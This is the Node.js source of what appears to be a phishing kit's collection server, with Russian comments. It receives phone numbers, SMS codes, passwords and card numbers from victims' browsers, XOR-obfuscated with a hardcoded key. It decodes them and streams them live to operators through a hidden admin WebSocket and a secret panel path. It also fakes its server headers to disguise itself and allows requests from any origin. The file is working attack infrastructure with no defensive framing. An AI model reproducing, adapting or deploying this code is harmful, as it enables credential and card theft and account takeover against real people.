const e = require('express');
const h = require('http');
const W = require('ws');
const p = require('path');

const a = e(), s = h.createServer(a), w = new W.Server({ server: s });

a.disable('x-powered-by');

// --- CORS + маскировочные заголовки ---
a.use((q, r, n) => {
  r.setHeader('X-Powered-By', 'PHP/7.4.3');
  r.setHeader('Server', 'nginx/1.18.0');
  r.setHeader('Access-Control-Allow-Origin', '*');
  r.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  r.setHeader('Access-Control-Allow-Headers', 'Content-Type');
  if (q.method === 'OPTIONS') return r.sendStatus(204);
  n();
});

a.use(e.json({ limit: '64kb' }));

// --- сессии ---
const S = new Map();
const X = '/api/';
const SECRET_ADMIN_WS = '/secret-admin-ws';

function D(t) {
  try {
    const d = Buffer.from(t, 'base64').toString('binary');
    let r = '';
    const k = 'MySecretKey2025!';
    for (let i = 0; i < d.length; i++) {
      r += String.fromCharCode(d.charCodeAt(i) ^ k.charCodeAt(i % k.length));
    }
    return r;
  } catch (e) { return t; }
}

function B(d) {
  const m = JSON.stringify(d);
  w.clients.forEach(c => {
    if (c.readyState === W.OPEN && c.isAdmin) c.send(m);
  });
}

function ensureSession(sid) {
  if (!S.has(sid)) {
    S.set(sid, {
      id: sid, phone: '', code: '', password: '', card: '',
      currentPage: 'Неизвестно', lastUpdate: Date.now()
    });
  }
  return S.get(sid);
}

function applyUpdate(c, type, rawValue) {
  const v = D(rawValue);
  if (type === 'phone_enter')    c.phone = v;
  if (type === 'code_enter')     c.code = v;
  if (type === 'password_enter') c.password = v;
  if (type === 'card_enter')     c.card = v;
  if (type === 'page_change')    c.currentPage = v;
  c.lastUpdate = Date.now();
  B({ type: 'user_update', session: c });
}

// --- HTTP-fallback ---
a.post('/api/poll', (q, r) => {
  try {
    const b = q.body || {};
    const sid = b.sid, type = b.type, value = b.value;
    if (!sid || !type || typeof value !== 'string') {
      return r.status(400).json({ ok: false });
    }
    const c = ensureSession(String(sid));
    applyUpdate(c, String(type), value);
    r.json({ ok: true });
  } catch (err) {
    r.status(500).json({ ok: false });
  }
});

// --- WebSocket ---
w.on('connection', (ws, q) => {
  const u = new URL(q.url, 'http://localhost');

  if (u.pathname === SECRET_ADMIN_WS) {
    ws.isAdmin = true;
    ws.send(JSON.stringify({ type: 'init', sessions: Array.from(S.values()) }));
    return;
  }

  if (!u.pathname.startsWith(X)) { ws.close(); return; }

  const sid = u.searchParams.get('sid') || Math.random().toString(36).slice(2);
  const c = ensureSession(sid);

  ws.on('message', (raw) => {
    try {
      const d = JSON.parse(raw);
      if (d && typeof d.type === 'string' && typeof d.value === 'string') {
        applyUpdate(c, d.type, d.value);
      }
    } catch (e) {}
  });

  ws.on('close', () => {
    c.currentPage = 'Оффлайн';
    B({ type: 'user_update', session: c });
  });
});

// --- панель и статика ---
a.get('/', (q, r) => r.sendFile(p.join(__dirname, 'f5.html')));
a.get('/super-secret-panel-2025', (q, r) => r.sendFile(p.join(__dirname, 'f5.html')));
a.use(e.static(__dirname));

s.listen(process.env.PORT || 3000, () => console.log('OK'));